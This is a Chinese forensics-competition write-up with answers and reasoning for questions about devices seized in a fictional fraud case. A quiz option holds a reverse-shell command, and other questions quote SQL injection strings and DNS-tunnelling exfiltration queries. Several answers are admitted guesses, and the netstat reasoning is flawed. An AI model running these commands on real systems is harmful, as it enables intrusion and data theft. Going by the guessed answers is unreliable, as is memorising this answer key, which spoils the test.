iv) sh -i 5<> /dev/tcp/10.10.10.10/9000 0<&5 1>&5 2>&5 (4分)

> A. i
>
> B. ii
>
> C. iii
>
> D. iv

```
D
```

- [填空题]参考材料5.pdf,Ben输入了“find / -perm -4000 2>/dev/null”后,显示了材料5.pdf的內容,這些內容所显示的内容除具有执行权限,还设置了什么? (答案格式:请以大写英文字母作答输入答案) (4分)

```
SUID
```

这条命令就是用来查看有suid特殊权限的文件的

- [单选题]Ben发现了下面的命令import pty; pty.spawn(“/bin/bash”),它的功能是? (4分)

> A. 在 shell 中导入 Python 函数
>
> B. 允许 shell 执行 Python 命令
>
> C. 获取比 www-data 用户更高权限的交互式 shell
>
> D. 以上皆不是

```
D
```

就是创建一个当前用户下的可交互的shell 不能提升权限

## Ben的笔记本部分

- [填空题]你注意到Ben的笔记本电脑上安装了暗网 Tor,请回答以下问题。 Ben应该输入什么命令来在 Kali Linux 中执行 Tor 浏览器? (答案格式:小写英文字母和符号’-‘混合作答,例如:abc-def) (4分)

```
tor-browser
```

- [单选题]

参考Ben_Laptop.zip,Ben经常使用 Tor 浏览器,该 Tor 浏览器把多少个 .onion 链接添加为书签? (2分)

> A. 1
>
> B. 2
>
> C. 3
>
> D. 4

```
D
```

比较迷惑的一道题 从取证软件和我进行仿真查看书签记录的结果来看 明显是超过四个 只能选择最多的了

![](./images/67.webp)

![](./images/68.webp)

- [单选题]在检查Ben的记录时,发现了Port 9151的连接,那是指Ben在使用什么浏览器? (2分)

> A. Chrome
>
> B. Tor
>
> C. Duckduckgo
>
> D. Edge

```
B
```

9151端口经常被用于控制tor浏览器的本地SOCKS代理端口

- [判断题]参考材料6.pdf,应该保持默认设置,以便 Firefox 浏览器使用 Tor 网络? (2分)

> 正确
>
> 错误

```
正确
```

![](./images/69.webp)

proxychains 正在使用 Tor 网络（通过 127.0.0.1:9050）进行代理。通常，Firefox 浏览器使用 Tor 网络时，应该保持默认的 proxychains 配置，确保 Firefox 流量通过 Tor 网络传输，而不直接连接到互联网。

因此保持默认设置是合适的，以确保 Firefox 浏览器通过 Tor 网络使用代理。

- [单选题]参考Ben_Laptop.zip,Ben使用 OpenVPN 5.196.64.231 多少天? (答案格式:只需使用阿拉伯数字回答) (2分)

> A. 1
>
> B. 2
>
> C. 3
>
> D. 4

```
B
```

这题是选择找到openvpn的日志文件

![](./images/70.webp)

导出后查看 发现只有2024年8月10日和2024年8月16日两天的日志记录 判断使用openvpn5.196.64.231两天

![](./images/71.webp)

- [填空题]参考Ben_Laptop.zip,他使用了哪种算法加密密码? (答案格式:大写英文字母和符号’-‘ 混合组成) (2分)

```
AES-256-CBC
```

这题选择查看openvpn的配置文件config.json 导出查看找到AES-256-CBC

![](./images/72.webp)

- [单选题]在2024年8月16日17:40:06,发生了什么? i) 无法在套接字(socket)上执行操作 ii) 系统缺乏足够的缓冲区空间 iii) 队列(queue)已满｡ (提示: 1)套接字是用于网络通信的编程接口,允许程序在网络上发送和接收数据, 2) 队列已满是程序试图将更多的元素插入到一个已经达到容量上限的队列中) (2分)

> A. i&ii
>
> B. ii & iii
>
> C. i&iii
>
> D. 以上皆是

```
D
```

这题依旧是翻日志 找到题干中说的时间 对应中这部分内容

![](./images/73.webp)

这行英文翻译过来其实就是题干中的i、ii、iii描述

- [单选题]调查员把一只属于Ben的U盘和一张SD卡交给了你进行分析｡ 参考Ben_USB.e01,是什么导致了“满汉全席.jpg”和“满汉全席Secret.jpg”之间的大小差异? (2分)

> A. 档案嵌入其中
>
> B. 像素差异
>
> C. MAC 时间更改
>
> D. 错误的档扩展名

```
A
```

~~太好了，是misc，我们有救了(bushi)~~

取证大师里面找到这两个文件 提取出来

![](./images/74.webp)

放010里面看一下 很明显后面多了一个文件

![](./images/75.webp)

- [填空题]参考BenSDCard.e01,Ben的SD卡的解密密码是? (2分)

```
IamRich123!
```

接上题 从满汉全席Secret.jpg后面提出来一个doc文件 里面有bitlocker密钥和解密密码

![](./images/76.webp)

- [填空题]参考Ben_Laptop.zip,在2024/08/23 14:54:59 UTC+8,Ben 浏览了哪个网站? (答案格式: “<https://xxxxxx.com/>“) (1分)

```
https://teamviewer_internal/
```

在edge浏览器中找到题干所说时间的历史记录

![](./images/77.webp)

- [填空题]参考Ben_Laptop.zip,Ben 浏览上一题所述的网站时连接到他的计算机的 Wi-Fi MAC 地址是? (答案格式:”A1:B2:C3:D4:E5:F6”) (1分)

```
90:61:AE:C0:90:C2
```

找不到准确的时间 但是在这个时间段内可以看到都是连接的同一个wifi

![](./images/78.webp)

- [单选题]参考Ben_Laptop.zip和Ben_Jumpstation.zip,回答以下问题: Ben的计算机使用下列哪款远程桌面软件访问了Ben的跳转站(Jumpstation)? i:向日葵远程控制 ii:AnyDesk iii:TeamViewer (2分)

> A. i&iii
>
> B. ii&iii
>
> C. 只有iii
>
> D. 只有ii

```
C
```

同下面第73题

## Ben的跳转站部分

- [填空题]

参考Ben_Jumpstation.zip,Ben的跳转站 (Jumpstation)IP 地址和子网掩码(Subnet mask)是什么? (答案格式:192.168.1.1/28) (1分)

~~我是软件小子~~

![](./images/79.webp)

192.168.182.128/24

- [填空题]

参考Ben_Jumpstation.zip,在Ben的跳转站(Jumpstation)上,该远程桌面软件中的访问ID是什么? (答案格式:请用阿拉伯数字作答) (2分)

![](./images/80.webp)

687062512

有向日葵和teamview这些软件

但是看记录只有teamview有连接记录

- [填空题]

参考Ben_Jumpstation.zip,Alice何时从跳转站(Jumpstation)下载了文件?（请以UTC+8回答） (答案格式:YYYY-MM-DD HH:MM:SS) (2分)

未找到

- [单选题]

参考Ben_Jumpstation.zip,有多少个访问ID连接过跳转站 (Jumpstation)? (2分)

> A. 1
>
> B. 2
>
> C. 5
>
> D. 6

![](./images/81.webp)

五个

- [单选题]您正在检查来自 Web 应用程序防火墙的 HTTP流量日志,并注意到以下日志条目: [2023-10-15 11:45:12] “GET /search?q=%27%3B+SHUTDOWN+– HTTP/1.1” 500 [2023-10-15 11:45:15] “GET /search?q=%27+UNION+SELECT+password+FROM+users+– HTTP/1.1” 200 [2023-10-15 11:45:18] “GET /search?q=%27+OR+1%3D1+– HTTP/1.1” 200 根据这些日志条目,下列哪项陈述正确识别了攻击的类型和目标组件? i. 正在尝试 SQL 注入攻击｡ ii. 攻击者瞄准的是 Web 应用程序的数据库｡ iii. 正在执行跨站点脚本 (XSS)攻击｡ iv. 正在瞄准 Web 服务器的操作系统｡ (2分)

> A. i & ii
>
> B. ii & iii
>
> C. i & iv
>
> D. iii & iv

```
A
```

很明显的联合注入查询密码的sql语句 描述i、ii是正确的

- [单选题]在对网络日志进行取证分析时,您发现内部主机向可疑網域发出了不寻常的 DNS 查询 Timestamp:2024-09-23 12:00:00 Query:dGhpc3Bj.susdomain.com Type:TXT Timestamp:2024-09-23 12:05:00 Query:cGFzc3dvcmRpcw==.susdomain.com Type:TXT Timestamp:2024-09-23 12:10:00 Query:TWVpeWEyMDI0.susdomain.com Type:TXT 结果顯示包含大量 base64 编码数据,攻击者使用了什么技术? (2分)

> A. 域生成算法 (DGA)用于 C2 通信
>
> B. 快速通量 DNS 用于隐藏恶意服务器
>
> C. DNS 缓存投毒用于复位向流量
>
> D. DNS 隧道用于数据泄露

```
D
```

从提供的信息中可以看出，内部主机向可疑域发出了多次DNS查询，这些查询中的数据是Base64编码的。这种行为通常与通过DNS协议传输数据的技术有关。

具体分析如下：

DNS查询中包含Base64编码的数据（如dGhpc3Bj、cGFzc3dvcmRpcw==等），这表明攻击者可能在使用DNS查询来传输信息。

这种技术通常被称为DNS隧道，用于在正常的DNS查询中嵌入、传输和隐藏数据，从而绕过传统的网络监控手段进行数据泄露或命令控制通信。

基于上述分析，攻击者使用的技术是：DNS 隧道用于数据泄露

DNS隧道是一种利用DNS协议将数据隐写在DNS查询或响应中的技术，可以用于绕过防火墙或监控系统进行隐秘通信。

- [单选题]在检查内部客户端和外部服务器之间的捕获包,您注意到以下Transport Layer Security (TLS) 握手消息: Client Hello: Supported Versions:TLS 1.0, TLS 1.1, TLS 1.2 Cipher Suites:TLS_RSA_WITH_3DES_EDE_CBC_SHA, TLS_RSA_WITH_RC4_128_SHA Server Hello: Selected Version:TLS 1.0 Cipher Suite:TLS_RSA_WITH_RC4_128_SHA 鉴于客户端和服务器都支持更高版本的 TLS 和更强的加密套件,下列哪些是降级的合理解释? i. 中间人攻击导致协议降级｡ ii. 错误配置导致回退到较弱的加密方式｡ iii. 由于客户端与服务器的兼容性问题,属于正常操作｡ (2分)

> A. i & ii
>
> B. 只有ii
>
> C. 只有i
>
> D. 以上皆是

```
A
```

在 TLS 握手中，降级到较低的 TLS 版本和较弱的加密套件通常有两种合理解释：

中间人攻击（选项 i）：

中间人攻击可能迫使通信双方使用较低版本的 TLS 或较弱的加密套件，以便更容易拦截或解密传输内容。

攻击者可能通过篡改握手数据来引导客户端和服务器使用不安全的加密方式。

错误配置（选项 ii）：

客户端或服务器的配置不当也可能导致降级，例如优先选择不安全的加密套件或没有启用更高版本的 TLS。

错误配置可能是由于服务器端设置不符合最佳安全实践，导致连接回退到支持的最低版本和加密套件。

选项 iii 的解释：

兼容性问题导致的正常操作在本题中不太合理。题干指出客户端和服务器都支持更高版本和更强的加密套件，因此这种情况不应属于兼容性问题导致的正常操作。

- [单选题]參考以下HTTP访问日誌片段: 192.168.1.1 - - [12/Oct/2023:14:55:36 +0000] “GET /index.html HTTP/1.1” 200 1024 192.168.1.15 - - [12/Oct/2023:14:56:10 +0000] “POST /login.php HTTP/1.1” 200 512 192.168.1.10 - - [12/Oct/2023:14:57:01 +0000] “GET /admin/dashboarD:php HTTP/1.1” 403 256 192.168.1.20 - - [12/Oct/2023:14:58:25 +0000] “GET /index.html HTTP/1.1” 200 1024 哪个IP地址试图访问受限页面? (2分)

> A. 192.168.1.15
>
> B. 192.168.1.10
>
> C. 192.168.1.20
>
> D. 192.168.1.1

```
B
```

整理一下

```
192.168.1.1 - - [12/Oct/2023:14:55:36 +0000] "GET /index.html HTTP/1.1" 200 1024
192.168.1.15 - - [12/Oct/2023:14:56:10 +0000] "POST /login.php HTTP/1.1" 200 512
192.168.1.10 - - [12/Oct/2023:14:57:01 +0000] "GET /admin/dashboarD:php HTTP/1.1" 403 256
192.168.1.20 - - [12/Oct/2023:14:58:25 +0000] "GET /index.html HTTP/1.1" 200 1024
```

这四条日志记录中 第三条在ip192.168.1.10访问/admin/dashboarD:php时返回了 **403** 错误代码，表示该页面是受限的

- [单选题]參考以下网络数据包捕获的十六进制部分: 0000 00 1a a0 b0 c0 d0 00 1b c1 d1 e1 f1 08 00 45 00 0010 00 3c 1c 46 40 00 40 06 a6 ec c0 a8 01 0a c0 a8 0020 01 14 00 50 d1 5c 1a 2b 3c 4d 5e 6f 70 80 90 a0 0030 b0 c0 d0 e0 f0 00 00 00 00 50 02 20 00 b5 e2 00 数据包的源IP地址是什么? (2分)

> A. 192.168.1.10
>
> B. 192.168.1.20
>
> C. 10.0.0.1
>
> D. 172.16.0.1

```
A
```

恢复一下 应该是

```
0000 00 1a a0 b0 c0 d0 00 1b c1 d1 e1 f1 08 00 45 00
0010 00 3c 1c 46 40 00 40 06 a6 ec c0 a8 01 0a c0 a8
0020 01 14 00 50 d1 5c 1a 2b 3c 4d 5e 6f 70 80 90 a0
0030 b0 c0 d0 e0 f0 00 00 00 00 50 02 20 00 b5 e2 00
```

源IP地址位于第26到29字节(c0 a8 01 0a) 所以应该是192.168.1.10

- [单选题]题目见描述（81） (2分)參考以下Wireshark捕获摘要:
  No. Time Source Destination Protocol Length Info
  1 0.000000 192.168.1.10 192.168.1.255 ARP 42 Who has 192.168.1.255? Tell 192.168.1.10
  2 0.005000 192.168.1.20 192.168.1.10 ICMP 98 Echo (ping) request
  3 0.010000 192.168.1.10 192.168.1.20 ICMP 98 Echo (ping) reply
  4 0.020000 192.168.1.30 192.168.1.10 TCP 66 12345 > 80 [SYN] Seq=0 Win=64240 MSS=1460
  5 0.025000 192.168.1.10 192.168.1.30 TCP 66 80 > 12345 [SYN, ACK] Seq=0 Ack=1 Win=64240 MSS=1460
  6 0.030000 192.168.1.30 192.168.1.10 TCP 54 12345 > 80 [ACK] Seq=1 Ack=1 Win=64240
  描述此捕获中发生的事件顺序｡

> A.
>
> Ping请求后发送ARP请求
>
> B.
>
> ARP请求、Ping交换和TCP握手
>
> C.
>
> TCP握手后发送ARP请求
>
> D.
>
> 仅存在ICMP流量

```
B
```

第1个数据包：源 192.168.1.10 向广播地址 192.168.1.255 发送 ARP 请求，扫描IP 地址 192.168.1.255

第2和第3个数据包：源 192.168.1.20 发送 ICMP Echo 请求（Ping），目的地址为 192.168.1.10，并得到 ICMP Echo 回复。

第4、5和6个数据包：源 192.168.1.30 向 192.168.1.10 发起 TCP 三次握手（SYN、SYN-ACK、ACK），尝试建立连接。

- [单选题]题目见描述（82） (2分)參考服务器上netstat命令的以下输出:
  Active Internet connections (servers and established)
  Proto Recv-Q Send-Q Local Address Foreign Address State
  tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN
  tcp 0 0 192.168.1.10:22 203.0.113.20:54321 ESTABLISHED
  tcp 0 0 192.168.1.10:80 198.51.100.5:12345 ESTABLISHED
  tcp 0 0 192.168.1.10:443 203.0.113.25:23456 ESTABLISHED
  哪些服务当前正在服务器上运行并监听?

> A.
>
> 在80端口上的SSH和54321端口上的HTTP
>
> B.
>
> 仅在22端口上的SSH
>
> C.
>
> 在22端口上的SSH,12345端口上的HTTP,以及443端口上的HTTPS
>
> D.
>
> 仅在23456端口上的HTTPS

```
C
```

根据提供的信息：

0.0.0.0:22 LISTEN 表示服务器正在监听 22端口，这是常见的 SSH 服务。

192.168.1.10:80 ESTABLISHED 表示在 80端口 上有一个与远程地址 198.51.100.5:12345 的 HTTP 连接。

192.168.1.10:443 ESTABLISHED 表示在 443端口 上有一个与远程地址 203.0.113.25:23456 的 HTTPS 连接。

因此，服务器上有 SSH 服务在 22端口 上监听，HTTP 服务在 80端口 上活跃，以及 HTTPS 服务在 443端口 上活跃。

- [单选题]参考以下电子邮件头信息: From:”John Doe” <[john.doe@example.com](mailto:john.doe@example.com)> To:”Jane Smith” <[jane.smith@company.com](mailto:jane.smith@company.com)> Date:Thu, 12 Oct 2023 19:00:00 +0000 Subject:Important Update Received:from unknown (HELO mail.example.com) (192.0.2.10) by mail.company.com with SMTP; Thu, 12 Oct 2023 19:00:05 +0000 X-Mailer:PHPMailer 5.2 识别可能表明电子邮件被伪造的任何异常｡ (2分)

> A.
>
> 使用了PHPMailer 5.2
>
> B.
>
> 电子邮件头部显示未知发件人
>
> C.
>
> 电子邮件在19:00:00发送,但在19:00:05接收
>
> D.
>
> 主题是”重要更新”

```
B
```

猜测Received:from unknown 显示未知发件人可能表明电子邮件被伪造

- [单选题]在网络取证中,您会检查TCP/IP数据包中的哪个字段来验证数据在传输过程中是否受到了破坏? (1分)

> A.
>
> TCP序列号
>
> B.
>
> 数据包大小
>
> C.
>
> 校验和(Checksum)
>
> D.
>
> 目标端口

```
C
```

- [单选题]以下哪个特征最能表明僵尸网络中的指挥与控制(C2)通信? (1分)

> A.
>
> 高频率的DNS查询到热门域名
>
> B.
>
> 数据包传至255.255.255.255
>
> C.
>
> 与远程服务器进行定期周期性通信
>
> D.
>
> 使用FTP协议进行过多的文件传输请求

```
C
```

僵尸网络的指挥与控制（C2）通信通常表现为 定期的周期性通信，即受感染的设备（僵尸主机）与远程C2服务器之间进行定时连接，以接收指令或发送数据。该周期性的通信是僵尸网络运作的核心，通常在没有明显的异常情况下进行。

- [单选题]在IP封包分析中，哪一個數值最能夠協助推斷封包經過的距離？ (1分)

> A.
>
> 由于路由无响应导致的数据包丢失增加
>
> B.
>
> IP封包中的TTL值
>
> C.
>
> ICMP回显回复中不匹配的序列号
>
> D.
>
> 路由器级别检查IP选项字段的异常

```
B
```

TTL（Time To Live，生存时间）字段是IP封包中的一个重要字段，表示数据包在网络中可以经过的最大跳数（即路由器的数量）。每当数据包经过一个路由器时，TTL值会减1。如果TTL值为0，数据包会被丢弃并发送ICMP“超时”消息回源主机。因此，TTL值是推测数据包经过的距离（即跳数）的直接依据。

- [单选题]通过从跳转站获得的信息(Ben_Jumpstation.zip),你认为Alice的笔记本电脑可能包含与犯罪相关的更多信息｡你建议调查员进一步扣押Alice的笔记本电脑进行分析｡ 参考Alice_Macbook.e01,计算机名称是? (1分)

> A.
>
> Alice’s MacBook Pro
>
> B.
>
> Alice’s Laptop
>
> C.
>
> Alice’s Mac
>
> D.
>
> Alice’s MacBook

```
A
```

![](./images/82.webp)

- [填空题]参考Alice_Macbook.e01,Alice的计算机运行的macOS Monterey版本是? (答案格式:123.456.789) (1分)

```
12.7.4
```

![](./images/83.webp)

- [填空题]参考Alice_Macbook.e01,Alice的计算机的EN0 MAC地址是? (答案格式: xx:xx:xx:xx:xx:xx, 小写英文字母和阿拉伯数字混合组成) (1分)

```
F4:5C:89:A1:C0:07
```

![](./images/84.webp)

- [填空题]参考Alice_Macbook.e01,Alice在2024年8月19日收到了一个包含15个人个人资料的Excel文件,她是从哪一个平台下载这个文件的? (答案格式: 请用小写英文作答 (无须留空白位),例如:facebook) (2分)

```
whatsapp
```

这个其实直接看Alice的Mobile手机是最好的 是John在whatsapp上发到三五成群这个群聊里面的 时间就是8月19日

![](./images/85.webp)

![](./images/86.webp)

- [填空题]承上题,参考Alice_Macbook.e01,Alice是何时在她的Mac上安装了上述应用程序? (答案格式:YYYY-MM-DD HH:MM) (2分)

```
2024-08-19 09:57:00
```

找到WhatsApp安装程序的下载记录 我更倾向于访问时间是安装时间

![](./images/87.webp)

- [填空题]参考Alice_Macbook.e01,Alice在2024年8月19日在计算机上截取了两张屏幕截图,都是关于安置客服人员的电骗中心位置,她是使用哪个浏览器来搜索这个位置? (1分)

```
safari
```

先找到这两张截图

![](./images/88.webp)

在safari浏览器中找到最近关闭过谷歌地图的记录

![](./images/89.webp)

- [填空题]参考Alice_Macbook.e01,她的计算机的Team Viewer ClientID是多少? (答案格式:只需使用阿拉伯数字回答) (1分)

```
358639376
```

![](./images/90.webp)

- [单选题]参考Alice_Macbook.e01,Alice曾经登录Teamviewer并获取一个包含个人数据的excel文件,Alice是透过以下哪一个方法登录Teamviewer以获取该文件? (2分)

> A.
>
> Teamviewer Desktop Application
>
> B.
>
> web.teamviewer.com
>
> C.
>
> Anydesk
>
> D.
>
> 以上皆不是

```
A
```

- [单选题]承上题,上述包含个人数据文件的文件名是? (2分)

> A. newfile.xlsx
>
> B. personal_data.xlsx
>
> C. Personal_details_2.xlsx
>
> D. Kingsoft_Et_Stocka.xlsx

```
C
```

![](./images/91.webp)

- [填空题]承上题,参考Alice_Macbook.e01,Alice是何时通过Teamviewer 获取上述包含个人资料的文件的? (答案格式:YYYY-MM-DD HH:MM) (2分)

```
2024-08-23 17:31:53
```

![](./images/92.webp)

- [填空题]参考Alice_Macbook.e01,Alice透过Teamviewer连接另一台计算机以获取文件的Teamviewer ID是多少? (答案格式:只需使用阿拉伯数字回答) (2分)

## John的笔记本部分

- [填空题]同样,跳转站(Ben_Jumpstation.zip)也指向一些可能从John的桌面计算机获取的关键信息。 参考John_Desktop.e01, 系统最后关机时间是? (答案格式:YYYY-MM-DD HH:MM:SS) (2分)

```
2024-08-20 17:40:05
```

![](./images/93.webp)

- [单选题]参考John_Desktop.E01, 系统连接USB SanDisk 3.2Gen 1, 其序列号是? (2分)

> A. 01010de54f417fee2292cb6b6ed760608009cace6e76a
>
> B. D9644B9861A106C9DB4FD4599863C856C6789384B
>
> C. 4f7b6f8fc20f74329994f7d3fac6920a8d0ecd33fabad423
>
> D. 8fe24bf440f2def1c5182e1a27a4c183f5d6024b758c803

```
A
```

这里可以在USB使用记录中找到序列号 但是只能得到前20位 可以判断出是A选项

![](./images/94.webp)

- [判断题]参考John_Desktop.e01, 于2024年8月28日13时57分21, John曾连接过Meta Quest 3吗? (2分)

> 正确
>
> 错误

```
正确
```

找到这个usb设备信息

![](./images/95.webp)

发现最后接入时间： 2024-08-28 13:57:06 最后弹出时间： 2024-08-28 14:15:12 那么可以判断在2024年8月28日13时57分21 John可能连接过Meta Quest 3这个USB设备

- [填空题]参考John_Desktop.E01, John在何时打开了Joshe investment.JPG文件? (答案格式:YYYY-MM-DD HH:MM:SS) (2分)

```
2024-08-01 16:13:08
```

![](./images/96.webp)

- [填空题]参考John_Desktop.e01, 用户 “DESKTOP-HDKJIJJ” 的安全标识符(SID)是? (答案格式:大写英文字母,阿拉伯数字和符号’-‘ 混合组成) (2分)

```
S-1-5-21-938709476-2694722248-4044499888-1001
```

![](./images/97.webp)

- [单选题]参考John_Desktop.e01, 有多少个用户帐户是停用(disabled)? (2分)

> A. 1
>
> B. 2
>
> C. 3
>
> D. 5

![](./images/98.png)

虽然有四个停用，但是只有一个是有密码且登录过的，其他的都是系统账户

`A`

- [填空题]参考John_Desktop.E01, 该计算机被动态主机配置协议(DHCP) 所分配的IP位址是? (答案格式:123.123.123.123) (2分)

```
172.20.10.2
```

![](./images/99.webp)

- [单选题]参考John_Desktop.E01, DF_2024_08_29_10_01_27_906.mp4 是什么类型的视频? (2分)

> A. 自我介绍
>
> B. 产品锁售
>
> C. 深伪视频
>
> D. 足球比赛

```
C
```

找到这个视频 一眼ai换脸 是深伪视频

![](./images/100.webp)

## VR眼镜部分

~~CtrlF大法好~~

安卓系统的VR眼镜

- [单选题]在搜查John住所期间,调查员检取了一副虛疑實景 (VR) 眼鏡进行了取证检查。 参考Quest_3_2G0YC5ZFB307D7.zip 文件,虛疑實景 (VR) 眼鏡有多少个使用者? (3分)

> A. 1
>
> B. 2
>
> C. 3
>
> D. 4

`A`

![](./images/101.webp)

- [单选题]参考Quest_3_2G0YC5ZFB307D7.zip,VR 眼鏡默认安装了什么即时通讯软件 (Instant Messaging App)? (3分)

> A. WeChat
>
> B. LINE
>
> C. WhatsApp
>
> D. Telegram

`C`

![](./images/102.webp)

- [填空题]参考Quest_3_2G0YC5ZFB307D7.zip, 虛疑實景 (VR) 眼鏡应用程序”Gun Raiders”的版本是? (答案格式:1.2.3) (2分)

`10.6.5`

![](./images/103.webp)

- [判断题]参考Quest_3_2G0YC5ZFB307D7.zip,VR 眼镜应用程序”Gun Raiders”,可以启动设备发现或操纵蓝牙 (2分)

> 正确
>
> 错误

`正确`

类比apk中的AndroidManifest.xml里的权限写法

![](./images/104.webp)

- [填空题]参考Quest_3_2G0YC5ZFB307D7.zip,在DCIM 文件夹内,VR 眼镜有多少视频的文件修改时间是2024年8月13日? (答案格式:请以阿拉伯数字作答) (2分)

`3`

到`\Quest_3_2G0YC5ZFB307D7\android_shared\sdcard\DCIM\v`目录下去找，修改日期排序

![](./images/105.webp)

- [填空题]

参考Quest_3_2G0YC5ZFB307D7.zip,在提供的网络信息中,虛疑實景 (VR) 眼鏡’wlan0’ 网络接口的 IPv4 地址是? (答案格式:123.123.123.123) (2分)

`192.168.1.142`

![](./images/106.webp)

## NAS部分

除了以上John的所有设备之外,调查员还发现了一台NAS存储设备,并转交你进行分析｡ 参考 John_NAS_1.E01 和 John_NAS_2.E01,它是哪一种独立磁盘冗余阵列 (RAID)? (2分)

> A. RAID 0
>
> B. RAID 1
>
> C. RAID 5
>
> D. 以上皆不是

`A`

首先在比赛之前，看案情说明，可以发现题目给了两个nas盘，所以初步判断是raid0加密

注：UFS永远的神，把两个NAS拖进去，就出来答案了

![](./images/107.webp)

- [判断题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,该NAS的容量有512GB (2分)

> 正确
>
> 错误

![](./images/108.webp)

`错误`

怎么算都没有512G

- [单选题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,该NAS的可用空间有多少? (3分)

> A. 512GB
>
> B. 426GB
>
> C. 417GB
>
> D. 9.4GB

![](./images/109.webp)

这样选择导出分析很快

![](./images/110.webp)

426G

- [判断题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,该NAS 的文件系统格式是EXT3 (2分)

> 正确
>
> 错误

同上EXT4

`错误`

- [单选题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,该NAS 的用户人数有多少个? (2分)

> A. 1
>
> B. 2
>
> C. 3
>
> D. 4

![](./images/111.webp)

检查shadow文件，如果把guset算上是三个用户

但我这里认为是两个

一个admin一个johnkiller

- [单选题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,该 NAS 内有多少张圖片标示 ‘This is a Child PORN PHOTO’ ? (2分)

> A. 1
>
> B. 2
>
> C. 3
>
> D. 4

![](./images/112.webp)

有一个是删除文件后面会提到，所以这里应该是四个

D

- [填空题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,视频 ING_VID_8081695_10s.mp4 在什么时候放进 NAS 内? (答案格式:YYYY-MM-DD HH:MM:SS) (3分)

![](./images/113.webp)

2024-08-08 10:59:40

直接看创建时间

- [填空题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,dcdb711a52a94fe9b6eb742a6919410D.mp4是在哪个网站下载的? (答案格式:[www.abcd.com](http://www.abcd.com/)) (3分)

![](./images/114.webp)

原始数据搜索可以找到这个下载地址

但是不确定是上面的地址还是下面的这个

比赛的时候我们选择了[www.vishi.com](http://www.vishi.com/)

- [填空题]

参考John_Desktop.E01,John 访问NAS的网络地址是? (答案格式:123.123.123.123) (2分)

![](./images/115.webp)

去John里看浏览器记录，发现了这个

169.254.43.127

- [单选题]

参考John_Desktop.E01, 该 NAS 的网络驱动器盘符(Network Drive Letter)是? (2分)

> A. A
>
> B. C
>
> C. Z
>
> D. F

![](./images/116.webp)

John的电脑直接访问Z盘访问了NAS里面的文件

因此确定是Z盘为网络驱动器盘符

- [判断题]

参考John_Desktop.E01, John_NAS_1.E01 和 John_NAS_2.E01, 当中的v文件夹内的视频及照片数量是相同的? (2分)

> 正确
>
> 错误

![](./images/117.webp)

比对一下发现数量是一样的

`正确`

- [填空题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,该NAS的a文件夹中, “1.jpeg” 是由哪个网站生成? (答案格式: abcd.com) (2分)

![](./images/118.webp)

1.jpeg一看就是ai生成的照片

查看edge访问记录，发现这个人先是搜了一堆明星图片，还搜了ai制作图片的消息

但我没有找到在线生成的记录

最后发现John从GitHub上找了个开源项目，显然是个ai换脸项目

于是我的答案是

GitHub.com

有点滑稽，欢迎大佬点评

- [填空题]

参考 John_NAS_1.E01 和 John_NAS_2.E01,该NAS的c文件夹中, 有一个被删除了的照片, 它的名称是什么? (答案格式:小写英文字母,阿拉伯数字和符号’-‘ 混合组成, 例如: 123-abcf-456.jpg) (2分)

这个照片就是上文的被删除的图片

![](./images/119.webp)

203533-17158629334c7d.jpg

- [填空题]

根据你以上的发现,你直觉认为有无辜的人被雇为所谓的客服人员,他们的安全仍然存在疑虑。你决定再次查看Alice的手机镜像以确认你的推测。 参考Alice_Mobile.bin,于2024年8月16日,Alice使用外送程序 “Foodpanda” 于哪间店铺点餐? (答案格式:大写英文字母,例如: GOODCAFE(CENTRAL)) (3分)

- [单选题]参考Alice_Mobile.bin,于2024年8月30日,Alice使用外送程序 “Foodpanda” 点餐用了哪种方式付款? (2分)

> A. 微信支付
>
> B. PayMe
>
> C. 支付宝
>
> D. 现金
>
> E. 信用卡

```
C
```

猜了个比较常见的支付宝

- [填空题]Alice_Mobile.bin,Alice最后使用外卖程序 “Foodpanda” 的日期? (答案格式:YYYY-MM-DD) (2分)
- [单选题]参考Alice_Mobile.bin,Alice要求安排”客务人员”逃到哪里? (2分)

> A. 埃及
>
> B. 阿根廷
>
> C. 巴西
>
> D. 哥伦比亚
>
> E. 南非

`E`

这部分题目蛮幸运的，团体赛开赛前下发容器密码后，即便题目未知，在火眼分析的过程中浏览了部分聊天记录，关注到了这部分内容

![](./images/120.webp)

- [单选题]参考Alice_Mobile.bin,Alice曾经向“客服人员”发送一张照片, 指出上船地点的位置, 拍摄这张照片的GPS经纬值是什么? (2分)

> A. 22.474444444444, 114.039722222222
>
> B. 22.473611111111, 114.042777777778
>
> C. 22.475277777778, 114.038888888889
>
> D. 22.475000000007, 114.035833333333
>
> E. 22.476388888889, 114.036388888889

`A`

在客服群里找到，跳转到源文件后导出

![](./images/121.webp)

![](./images/122.webp)

脚本转换

![](./images/123.webp)

- [单选题]参考Alice_Mobile.bin,根据多媒体文件的分析,于2024年8月16日,Alice曾到哪里进行拍摄? 凭着你及团队的机智及专业知识,成功锁定犯罪团伙禁锢人质的位置｡行动单位根据你的讯息,迅速展开拯救行动,赶在被押离港前成功救出人质｡ (2分)

> A. 旺角
>
> B. 沙田
>
> C. 黄大仙
>
> D. 大生围
>
> E. 天水围

`D`

到图片里面按时间排序

![](./images/124.webp)

赛后根据经纬定位验证

![](./images/125.webp)
